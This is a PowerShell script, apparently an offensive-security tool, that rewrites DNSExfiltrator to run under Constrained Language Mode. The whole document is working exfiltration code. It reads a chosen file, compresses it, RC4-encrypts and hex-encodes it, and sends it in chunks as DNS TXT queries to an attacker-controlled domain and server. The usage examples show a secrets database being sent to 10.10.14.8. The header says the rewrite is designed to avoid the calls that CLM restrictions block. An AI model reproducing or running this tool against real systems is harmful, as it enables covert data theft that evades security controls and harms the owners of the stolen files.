<#
.SYNOPSIS
  CLM-safe rewrite of Arno0x/DNSExfiltrator Invoke-DNSExfiltrator.ps1.
  Same parameters as the original.  No Add-Type, no [System.*] calls,
  no assembly loading.  Works in PowerShell Constrained Language Mode.

.DESCRIPTION
  Reads a file, compresses it to a zip, RC4-encrypts it with the
  provided password, encodes the result into DNS subdomain labels,
  and sends them as TXT queries via nslookup.exe.

  Requires the companion dnsexfiltrator.py (Python 3) on the receiving end.

.PARAMETER i
  [MANDATORY] The file to exfiltrate.

.PARAMETER d
  [MANDATORY] The domain name to use for DNS requests.

.PARAMETER p
  [MANDATORY] Password used to encrypt the exfiltrated data.

.PARAMETER s
  [OPTIONAL] DNS server to use. Defaults to system DNS.

.PARAMETER t
  [OPTIONAL] Throttle time in milliseconds between requests. Default: 0.

.PARAMETER r
  [OPTIONAL] Maximum size in bytes for each DNS request. Default: 255.

.PARAMETER l
  [OPTIONAL] Maximum size in chars for each DNS label. Default: 63.

.EXAMPLE
  Import-Module .\Invoke-DNSExfiltrator.ps1
  Invoke-DNSExfiltrator -i C:\data.txt -d mydomain.com -p password
.EXAMPLE
  Invoke-DNSExfiltrator -i C:\data.txt -d mydomain.com -p password -s 10.10.14.8 -t 500
.EXAMPLE
  Invoke-DNSExfiltrator -i C:\secrets.db -d mydomain.com -p s3cret -s 10.10.14.8 -t 100 -r 200 -l 55
#>

function Invoke-DNSExfiltrator {
    param(
        [Parameter(Mandatory)]
        [Alias("InputFile")]
        [string]$i,

        [Parameter(Mandatory)]
        [Alias("DomainName")]
        [string]$d,

        [Parameter(Mandatory)]
        [Alias("Password")]
        [string]$p,

        [Alias("DNSServer")]
        [string]$s,

        [Alias("ThrottleTime")]
        [int]$t = 0,

        [Alias("RequestMaxSize")]
        [int]$r = 255,

        [Alias("LabelMaxSize")]
        [int]$l = 63
    )

    # -- CLM-safe helpers --------------------------------------------------

    function Get-FileBytes {
        param([string]$Path)
        if (-not (Test-Path $Path)) {
            Write-Host "[-] File not found: $Path" -ForegroundColor Red
            return $null
        }
        if ($PSVersionTable.PSVersion.Major -ge 7) {
            return ,(Get-Content -Path $Path -AsByteStream -Raw)
        } else {
            return ,(Get-Content -Path $Path -Encoding Byte -ReadCount 0)
        }
    }

    function ConvertTo-Hex {
        param([byte[]]$Data)
        $hex = ""
        foreach ($b in $Data) {
            $hex += "{0:x2}" -f $b
        }
        return $hex
    }

    function RC4-Transform {
        param([byte[]]$Data, [string]$Key)
        $state = @()
        for ($idx = 0; $idx -lt 256; $idx++) { $state += $idx }
        $keyChars = $Key.ToCharArray()
        $keyLen = $keyChars.Count
        $j = 0
        for ($idx = 0; $idx -lt 256; $idx++) {
            $j = ($j + $state[$idx] + [int]$keyChars[$idx % $keyLen]) % 256
            $tmp = $state[$idx]
            $state[$idx] = $state[$j]
            $state[$j] = $tmp
        }
        $result = New-Object byte[] $Data.Count
        $x = 0
        $y = 0
        for ($idx = 0; $idx -lt $Data.Count; $idx++) {
            $x = ($x + 1) % 256
            $y = ($y + $state[$x]) % 256
            $tmp = $state[$x]
            $state[$x] = $state[$y]
            $state[$y] = $tmp
            $k = $state[($state[$x] + $state[$y]) % 256]
            $result[$idx] = $Data[$idx] -bxor $k
        }
        return ,$result
    }

    function Send-Query {
        param([string]$Name, [string]$Srv)
        if ($Srv) {
            $null = nslookup.exe "-type=TXT" $Name $Srv 2>&1
        } else {
            $null = nslookup.exe "-type=TXT" $Name 2>&1
        }
    }

    # -- Main --------------------------------------------------------------

    $filePath = $i
    $domain = $d
    $password = $p
    $dnsServer = $s
    $throttle = $t
    $requestMax = $r
    $labelMax = $l

    if ($labelMax -gt 63) { $labelMax = 63 }
    if ($labelMax -lt 4) { $labelMax = 4 }

    $fileName = Split-Path $filePath -Leaf
    Write-Host "[*] DNSExfiltrator (CLM-safe rewrite)"
    Write-Host "[*] File: $filePath"

    # 1. Read file
    $rawBytes = Get-FileBytes -Path $filePath
    if (-not $rawBytes) { return }
    Write-Host "[*] Read $($rawBytes.Count) bytes"

    # 2. Compress to zip (matches original behavior)
    $tempZip = "$env:TEMP\dnsexfil_$(Get-Random).zip"
    Compress-Archive -Path $filePath -DestinationPath $tempZip -Force
    $zipBytes = Get-FileBytes -Path $tempZip
    Remove-Item $tempZip -Force
    Write-Host "[*] Compressed to $($zipBytes.Count) bytes"

    # 3. RC4 encrypt
    $encrypted = RC4-Transform -Data $zipBytes -Key $password
    Write-Host "[*] RC4 encrypted with password [$password]"

    # 4. Hex-encode
    $hexPayload = ConvertTo-Hex -Data $encrypted

    # 5. Split into label-sized chunks
    # Each hex char is 1 byte in the DNS label; labelMax limits label length
    $chunkSize = $labelMax
    if ($chunkSize % 2 -ne 0) { $chunkSize-- }

    $chunks = @()
    for ($ci = 0; $ci -lt $hexPayload.Length; $ci += $chunkSize) {
        $len = $chunkSize
        if (($ci + $len) -gt $hexPayload.Length) {
            $len = $hexPayload.Length - $ci
        }
        $chunks += $hexPayload.Substring($ci, $len)
    }

    $total = $chunks.Count
    $fnBytes = @()
    $fnStr = "$fileName|$total"
    foreach ($c in $fnStr.ToCharArray()) { $fnBytes += [byte][char]$c }
    $fnHex = ConvertTo-Hex -Data $fnBytes
    Write-Host "[*] Chunks: $total | Label size: $labelMax | Server: $(if ($dnsServer) { $dnsServer } else { 'system' })"
    Write-Host "[*] Domain: $domain"
    Write-Host ""

    # 6. Send INIT - split fnHex into 63-char labels if needed
    if ($fnHex.Length -le 63) {
        $initQ = "init.$fnHex.$domain"
    } else {
        $initLabels = @()
        for ($hi = 0; $hi -lt $fnHex.Length; $hi += 63) {
            $hLen = [math]::Min(63, $fnHex.Length - $hi)
            $initLabels += $fnHex.Substring($hi, $hLen)
        }
        $initQ = "init." + ($initLabels -join ".") + ".$domain"
    }
    Write-Host "[>] INIT"
    Send-Query -Name $initQ -Srv $dnsServer
    if ($throttle -gt 0) { Start-Sleep -Milliseconds $throttle }

    # 7. Send DATA chunks
    $startTime = Get-Date
    for ($seq = 0; $seq -lt $total; $seq++) {
        $q = "$seq.$($chunks[$seq]).$domain"
        $pct = [math]::Floor(($seq + 1) / $total * 100)
        Write-Host ("[>] {0,5}/{1}  ({2}%)" -f ($seq + 1), $total, $pct)
        Send-Query -Name $q -Srv $dnsServer
        if ($throttle -gt 0) { Start-Sleep -Milliseconds $throttle }
    }

    $elapsed = ((Get-Date) - $startTime).TotalSeconds
    Write-Host ""
    Write-Host "[+] Done - $($zipBytes.Count) bytes sent in $total queries ($([math]::Round($elapsed,1))s)" -ForegroundColor Green
}
